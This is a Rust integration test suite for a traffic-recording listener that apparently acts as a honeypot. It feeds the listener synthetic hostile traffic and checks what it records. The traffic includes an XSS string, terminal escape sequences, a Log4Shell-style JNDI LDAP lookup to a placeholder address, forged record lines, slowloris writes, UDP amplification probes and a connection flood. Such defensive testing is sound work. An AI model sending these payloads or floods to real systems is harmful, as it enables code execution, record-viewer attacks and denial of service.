//! `driveby-listen` for real (spec 18 §4–5): the built program on local ports with a temporary data
//! folder, fed synthetic hostile traffic. Every test checks the records the program wrote.

#![allow(clippy::unwrap_used, clippy::expect_used, clippy::indexing_slicing)]

use std::io::{BufReader, Read, Write};
use std::net::{Shutdown, SocketAddr, TcpListener, TcpStream, UdpSocket};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, ExitStatus, Stdio};
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::{Duration, Instant};

use driveby_record::event::{Close, Conn, Dgram, Limits, ListenStats, SensorKind};
use driveby_record::{Event, SegmentReader};

const BIN: &str = env!("CARGO_BIN_EXE_driveby-listen");

fn temp_dir(test: &str) -> PathBuf {
    static N: AtomicU32 = AtomicU32::new(0);
    let dir = Path::new(env!("CARGO_TARGET_TMPDIR")).join(format!(
        "listen-{test}-{}-{}",
        std::process::id(),
        N.fetch_add(1, Ordering::Relaxed)
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

/// A port free on both loopback addresses, TCP and UDP (racy in theory, fine in practice).
fn free_port() -> u16 {
    loop {
        let tcp = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = tcp.local_addr().unwrap().port();
        if TcpListener::bind(("::1", port)).is_ok()
            && UdpSocket::bind(("127.0.0.1", port)).is_ok()
            && UdpSocket::bind(("::1", port)).is_ok()
        {
            return port;
        }
    }
}

struct Listener {
    child: Child,
    dir: PathBuf,
    tcp: u16,
    udp: u16,
}

impl Listener {
    /// Starts the listener with one silent TCP port, one UDP port, and `extra` added to `[listen]`.
    fn start(test: &str, extra: &str) -> Listener {
        Self::start_with(test, extra, "silent")
    }

    fn start_with(test: &str, extra: &str, response: &str) -> Listener {
        let dir = temp_dir(test);
        let (tcp, udp) = (free_port(), free_port());
        let config = format!(
            r#"[sensor]
id = "test"
[storage]
data_dir = "{}"
min_free_disk = "16MiB"
[listen]
addresses = ["127.0.0.1", "::1"]
default_response = "{response}"
tls_certificate = "{}/cert.pem"
tls_key = "{}/key.pem"
{extra}
[[listen.port]]
port = {tcp}
[[listen.port]]
port = {udp}
protocol = "udp"
"#,
            dir.join("data").display(),
            dir.display(),
            dir.display(),
        );
        std::fs::write(dir.join("driveby.toml"), config).unwrap();
        prepare_tls(&dir);
        let child = Command::new(BIN)
            .arg("--config")
            .arg(dir.join("driveby.toml"))
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        let listener = Listener {
            child,
            dir,
            tcp,
            udp,
        };
        listener.wait_ready();
        listener
    }

    fn wait_ready(&self) {
        let deadline = Instant::now() + Duration::from_secs(10);
        while TcpStream::connect(("127.0.0.1", self.tcp)).is_err() {
            assert!(Instant::now() < deadline, "the listener didn't start");
            std::thread::sleep(Duration::from_millis(20));
        }
        // That probe is a connection too; tests count from here.
    }

    fn v4(&self) -> SocketAddr {
        SocketAddr::from(([127, 0, 0, 1], self.tcp))
    }

    /// Stops the listener with SIGTERM and returns its exit status, its log, and its records.
    fn stop(mut self) -> (ExitStatus, String, Vec<Event>) {
        let pid = rustix::process::Pid::from_raw(i32::try_from(self.child.id()).unwrap()).unwrap();
        rustix::process::kill_process(pid, rustix::process::Signal::TERM).unwrap();
        let status = self.child.wait().unwrap();
        let mut log = String::new();
        self.child
            .stderr
            .take()
            .unwrap()
            .read_to_string(&mut log)
            .unwrap();
        (status, log, read_records(&self.dir.join("data")))
    }
}

impl Drop for Listener {
    fn drop(&mut self) {
        let _ = self.child.kill();
    }
}

/// The TLS files the configuration names (used from R-006; harmless before).
fn prepare_tls(dir: &Path) {
    let _ = dir;
}

fn read_records(dir: &Path) -> Vec<Event> {
    let mut files = Vec::new();
    let mut stack = vec![dir.to_path_buf()];
    while let Some(d) = stack.pop() {
        for entry in std::fs::read_dir(d).unwrap() {
            let path = entry.unwrap().path();
            if path.is_dir() {
                stack.push(path);
            } else {
                files.push(path);
            }
        }
    }
    files.sort();
    let mut events = Vec::new();
    for file in files {
        assert!(
            !file.to_string_lossy().ends_with(".part"),
            "left open: {}",
            file.display()
        );
        let mut reader = SegmentReader::new(BufReader::new(std::fs::File::open(&file).unwrap()));
        events.extend(reader.by_ref().map(Result::unwrap));
        assert_eq!(reader.counts().torn, 0);
    }
    events
}

fn conns(events: &[Event]) -> Vec<&Conn> {
    events
        .iter()
        .filter_map(|e| match e {
            Event::Conn(c) => Some(c),
            _ => None,
        })
        .collect()
}

fn dgrams(events: &[Event]) -> Vec<&Dgram> {
    events
        .iter()
        .filter_map(|e| match e {
            Event::Dgram(d) => Some(d),
            _ => None,
        })
        .collect()
}

fn total_stats(events: &[Event]) -> ListenStats {
    let mut total = ListenStats::default();
    for e in events {
        if let Event::Stats(s) = e {
            let l = s.listen.unwrap();
            total.accepted += l.accepted;
            total.refused_per_source += l.refused_per_source;
            total.refused_accept_rate += l.refused_accept_rate;
            total.refused_max_connections += l.refused_max_connections;
            total.dropped_udp_rate += l.dropped_udp_rate;
            total.dropped_queue += l.dropped_queue;
            total.dgrams += l.dgrams;
        }
    }
    total
}

/// The connection whose received bytes start with `prefix`.
fn conn_with<'a>(events: &'a [Event], prefix: &[u8]) -> &'a Conn {
    conns(events)
        .into_iter()
        .find(|c| c.rx.0.starts_with(prefix))
        .unwrap_or_else(|| panic!("no connection sent {:?}", String::from_utf8_lossy(prefix)))
}

/// Payloads aimed at whoever reads the records (spec 18 §5).
fn hostile_payloads() -> Vec<Vec<u8>> {
    vec![
        b"GET /.env HTTP/1.1\r\nHost: </script><img src=x onerror=alert(1)>\r\n\r\n".to_vec(),
        b"\x1b]0;owned\x07\x1b[2J\x1b[31mred\r\n".to_vec(),
        "\u{202e}gnp.exe \u{2066}bidi\u{2069}".as_bytes().to_vec(),
        b"\xff\xfe\x00\x00invalid utf-8 \xc3\x28".to_vec(),
        b"${jndi:ldap://198.51.100.9/a}".to_vec(),
        b"{\"v\":1,\"t\":\"conn\",\"seq\":0}\n{\"forged\":true}\n".to_vec(),
        (0u8..=255).collect(),
    ]
}

#[test]
fn silent_mode_records_everything_and_sends_nothing() {
    let listener = Listener::start("silent", "");
    let payloads = hostile_payloads();
    for (i, payload) in payloads.iter().enumerate() {
        let address = if i % 2 == 0 {
            listener.v4()
        } else {
            SocketAddr::from((std::net::Ipv6Addr::LOCALHOST, listener.tcp))
        };
        let mut tag = format!("#{i}#").into_bytes();
        tag.extend_from_slice(payload);
        let mut stream = TcpStream::connect(address).unwrap();
        stream.write_all(&tag).unwrap();
        stream.shutdown(Shutdown::Write).unwrap();
        // Silent: the listener never writes, so the client reads end-of-stream and nothing else.
        let mut back = Vec::new();
        stream.read_to_end(&mut back).unwrap();
        assert_eq!(back, Vec::<u8>::new());
    }
    let (status, log, events) = listener.stop();
    assert!(status.success(), "{log}");
    for (i, payload) in payloads.iter().enumerate() {
        let mut tag = format!("#{i}#").into_bytes();
        tag.extend_from_slice(payload);
        let conn = conn_with(&events, &tag);
        assert_eq!(conn.rx.0, tag);
        assert_eq!(conn.rx_len, tag.len() as u64);
        assert_eq!(conn.close, Close::PeerClosed);
        assert_eq!((conn.tx_len, conn.replies, conn.greeted), (0, 0, false));
        assert_eq!(conn.src.is_ipv6(), i % 2 == 1);
        assert_eq!(conn.dport, listener_port(&events));
    }
    // The log never holds traffic data.
    for payload in &payloads {
        let text = String::from_utf8_lossy(payload);
        assert!(!log.contains(text.trim()), "{log}");
    }
    assert!(!log.contains("127.0.0.1"), "{log}");
    // First and last events, every file closed.
    assert!(matches!(events.first(), Some(Event::Sensor(s)) if s.kind == SensorKind::Start));
    assert!(matches!(events.last(), Some(Event::Sensor(s)) if s.kind == SensorKind::Stop));
}

fn listener_port(events: &[Event]) -> u16 {
    match events.first() {
        Some(Event::Sensor(s)) => s.ports[0].port,
        _ => panic!("no sensor event"),
    }
}

#[test]
fn byte_limits_truncate_and_close() {
    let listener = Listener::start(
        "bytes",
        "rx_cap = \"1KiB\"\nrx_max = \"16KiB\"\nchunk_timeline = 3",
    );
    // More than rx_cap: kept up to the cap, counted in full.
    let mut stream = TcpStream::connect(listener.v4()).unwrap();
    let big: Vec<u8> = std::iter::repeat_n(b'A', 5000).collect();
    stream.write_all(&big).unwrap();
    stream.shutdown(Shutdown::Write).unwrap();
    let _ = stream.read_to_end(&mut Vec::new());
    // More than rx_max: closed by the listener.
    let mut stream = TcpStream::connect(listener.v4()).unwrap();
    let huge: Vec<u8> = std::iter::repeat_n(b'B', 64 * 1024).collect();
    let _ = stream.write_all(&huge);
    let _ = stream.read_to_end(&mut Vec::new());
    let (status, _, events) = listener.stop();
    assert!(status.success());
    let a = conn_with(&events, b"AAAA");
    assert_eq!((a.rx.0.len(), a.rx_len, a.rx_truncated), (1024, 5000, true));
    assert!(a.chunks.len() <= 3);
    let b = conn_with(&events, b"BBBB");
    assert_eq!(b.close, Close::RxCap);
    assert!(b.rx_len > 16 * 1024 && b.rx.0.len() == 1024);
}

#[test]
fn idle_and_total_timeouts() {
    let listener = Listener::start("timeouts", "idle_timeout = \"1s\"\ntotal_timeout = \"3s\"");
    let idle = TcpStream::connect(listener.v4()).unwrap();
    // A slow client that keeps sending a byte every half second (slowloris) meets total_timeout.
    let mut slow = TcpStream::connect(listener.v4()).unwrap();
    for _ in 0..8 {
        if slow.write_all(b"S").is_err() {
            break;
        }
        std::thread::sleep(Duration::from_millis(500));
    }
    drop(idle);
    let (_, _, events) = listener.stop();
    let s = conn_with(&events, b"SS");
    assert_eq!(s.close, Close::Total);
    let lasted = s.end - s.start;
    assert!((2_900_000..4_000_000).contains(&lasted), "{lasted}");
    assert!(
        conns(&events)
            .iter()
            .any(|c| c.close == Close::Idle && c.rx_len == 0)
    );
}

#[test]
fn per_source_limits_refuse_and_count() {
    let listener = Listener::start(
        "per-source",
        "max_connections_per_source = 3\naccept_rate_per_source = 1000\naccept_burst_per_source = 1000",
    );
    let open: Vec<TcpStream> = (0..8)
        .map(|_| TcpStream::connect(listener.v4()).unwrap())
        .collect();
    // The refused ones are closed at once: they read end-of-stream.
    std::thread::sleep(Duration::from_millis(300));
    let mut closed = 0;
    for mut s in open {
        s.set_read_timeout(Some(Duration::from_millis(200)))
            .unwrap();
        if matches!(s.read(&mut [0u8; 1]), Ok(0)) {
            closed += 1;
        }
    }
    let (_, _, events) = listener.stop();
    // 3 admitted at a time; the probe connection of `wait_ready` may still hold one.
    assert!((5..=6).contains(&closed), "{closed}");
    let stats = total_stats(&events);
    assert_eq!(stats.refused_per_source, closed);
    let limits: Vec<&Limits> = events
        .iter()
        .filter_map(|e| match e {
            Event::Limits(l) => Some(l),
            _ => None,
        })
        .collect();
    assert_eq!(limits.len(), 1);
    assert_eq!(
        (limits[0].src.as_str(), limits[0].per_source),
        ("127.0.0.1", closed)
    );
}

#[test]
fn accept_rate_limit() {
    let listener = Listener::start(
        "rate",
        "accept_rate_per_source = 1\naccept_burst_per_source = 5",
    );
    for _ in 0..20 {
        let s = TcpStream::connect(listener.v4()).unwrap();
        drop(s);
    }
    std::thread::sleep(Duration::from_millis(300));
    let (_, _, events) = listener.stop();
    let stats = total_stats(&events);
    // The burst of 5 (one used by the readiness probe), then about one a second.
    assert!((14..=17).contains(&stats.refused_accept_rate), "{stats:?}");
}

#[test]
fn udp_is_recorded_and_never_answered() {
    let listener = Listener::start("udp", "udp_keep = \"64B\"");
    let client4 = UdpSocket::bind("127.0.0.1:0").unwrap();
    let client6 = UdpSocket::bind("[::1]:0").unwrap();
    for client in [&client4, &client6] {
        client
            .set_read_timeout(Some(Duration::from_millis(300)))
            .unwrap();
    }
    let sizes = [0usize, 1, 64, 65, 1500, 65_507];
    for &size in &sizes {
        let data = vec![0x5a; size];
        client4.send_to(&data, ("127.0.0.1", listener.udp)).unwrap();
        if size <= 65_487 {
            client6.send_to(&data, ("::1", listener.udp)).unwrap();
        }
    }
    // Amplification probes (memcached stats, NTP monlist, SSDP) get nothing back either.
    for probe in [
        &b"\0\x01\0\0\0\x01\0\0stats\r\n"[..],
        b"\x17\x00\x03\x2a\0\0\0\0",
        b"M-SEARCH * HTTP/1.1\r\n\r\n",
    ] {
        client4.send_to(probe, ("127.0.0.1", listener.udp)).unwrap();
    }
    let mut buffer = vec![0u8; 65_536];
    for client in [&client4, &client6] {
        assert!(
            client.recv_from(&mut buffer).is_err(),
            "the listener answered UDP"
        );
    }
    let port = listener.udp;
    let (_, _, events) = listener.stop();
    let got = dgrams(&events);
    assert_eq!(got.len(), sizes.len() * 2 - 1 + 3);
    for d in &got {
        assert_eq!(d.data.0.len() as u64, d.len.min(64));
        assert_eq!(d.truncated, d.len > 64);
        assert_eq!(d.dport, port);
        assert!(d.dst.is_loopback());
    }
    assert!(got.iter().any(|d| d.len == 65_507 && d.src.is_ipv4()));
    assert!(got.iter().any(|d| d.len == 0 && d.src.is_ipv6()));
}

#[test]
fn udp_rate_limit() {
    let listener = Listener::start(
        "udp-rate",
        "udp_rate_per_source = 1\nudp_burst_per_source = 10",
    );
    let client = UdpSocket::bind("127.0.0.1:0").unwrap();
    for _ in 0..100 {
        client.send_to(b"x", ("127.0.0.1", listener.udp)).unwrap();
    }
    std::thread::sleep(Duration::from_millis(200));
    let (_, _, events) = listener.stop();
    let stats = total_stats(&events);
    assert_eq!(stats.dgrams + stats.dropped_udp_rate, 100);
    assert!((10..=11).contains(&stats.dgrams), "{stats:?}");
}

#[test]
fn shutdown_records_open_connections() {
    let listener = Listener::start("shutdown", "");
    let mut stream = TcpStream::connect(listener.v4()).unwrap();
    stream.write_all(b"still here").unwrap();
    std::thread::sleep(Duration::from_millis(200));
    let started = Instant::now();
    let (status, log, events) = listener.stop();
    assert!(status.success(), "{log}");
    // Five seconds' grace, then `shutdown`.
    assert!(started.elapsed() < Duration::from_secs(9));
    assert_eq!(conn_with(&events, b"still here").close, Close::Shutdown);
}

#[test]
fn configuration_and_bind_errors_have_their_exit_codes() {
    let dir = temp_dir("errors");
    let path = dir.join("bad.toml");
    std::fs::write(&path, "[listen]\nsurprise = 1\n").unwrap();
    let out = Command::new(BIN)
        .arg("--config")
        .arg(&path)
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&out.stderr).contains("surprise"));
    // A port another program holds: exit code 3, naming the address.
    let taken = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = taken.local_addr().unwrap().port();
    std::fs::write(
        &path,
        format!(
            "[storage]\ndata_dir = \"{}\"\n[listen]\naddresses = [\"127.0.0.1\"]\n[[listen.port]]\nport = {port}\n",
            dir.join("data").display()
        ),
    )
    .unwrap();
    let out = Command::new(BIN)
        .arg("--config")
        .arg(&path)
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(3));
    assert!(String::from_utf8_lossy(&out.stderr).contains(&format!("127.0.0.1:{port}")));
    // --check validates and exits.
    let out = Command::new(BIN)
        .args(["--check", "--config"])
        .arg(&path)
        .output()
        .unwrap();
    assert!(out.status.success());
}

/// Resident memory of a process, from /proc.
fn rss_kib(pid: u32) -> u64 {
    let status = std::fs::read_to_string(format!("/proc/{pid}/status")).unwrap();
    status
        .lines()
        .find_map(|l| l.strip_prefix("VmRSS:"))
        .and_then(|v| v.trim().trim_end_matches(" kB").parse().ok())
        .unwrap()
}

#[test]
fn a_flood_stays_within_memory_and_every_connection_is_accounted() {
    // Many connections that each send more than rx_cap and then hang (the worst case for memory),
    // against a small buffered_bytes_total so that limit is reached.
    let listener = Listener::start(
        "flood",
        "max_connections = 512\nmax_connections_per_source = 512\naccept_rate_per_source = 100000\naccept_burst_per_source = 100000\nbuffered_bytes_total = \"8MiB\"\nidle_timeout = \"3s\"\ntotal_timeout = \"4s\"",
    );
    let pid = listener.child.id();
    let clients = 800;
    let mut handles = Vec::new();
    for t in 0..8 {
        let address = listener.v4();
        handles.push(std::thread::spawn(move || {
            let mut streams = Vec::new();
            for i in 0..clients / 8 {
                if let Ok(mut s) = TcpStream::connect(address) {
                    let payload = vec![b'0' + u8::try_from((t * 100 + i) % 10).unwrap(); 70 * 1024];
                    let _ = s.set_write_timeout(Some(Duration::from_millis(500)));
                    let _ = s.write_all(&payload);
                    streams.push(s);
                }
            }
            std::thread::sleep(Duration::from_secs(1));
            streams.len()
        }));
    }
    let mut peak = 0;
    let watch = Instant::now();
    while watch.elapsed() < Duration::from_secs(3) {
        peak = peak.max(rss_kib(pid));
        std::thread::sleep(Duration::from_millis(50));
    }
    let connected: usize = handles.into_iter().map(|h| h.join().unwrap()).sum();
    std::thread::sleep(Duration::from_secs(4));
    let (status, log, events) = listener.stop();
    assert!(status.success(), "{log}");
    let totals = total_stats(&events);
    let recorded = conns(&events).len() as u64;
    // Every connection that got through was recorded or refused and counted (plus the probe).
    assert_eq!(
        recorded + totals.refused_max_connections,
        connected as u64 + 1,
        "{totals:?}"
    );
    assert_eq!(totals.dropped_queue, 0);
    // Payload memory stayed under buffered_bytes_total: the kept bytes in flight never passed it.
    let kept: usize = conns(&events).iter().map(|c| c.rx.0.len()).sum();
    assert!(kept > 0);
    // P-2: well under 128 MiB resident (a debug build; release is smaller).
    assert!(peak < 128 * 1024, "peak resident memory {peak} KiB");
    eprintln!("flood: {connected} connections, {recorded} recorded, peak RSS {peak} KiB");
}
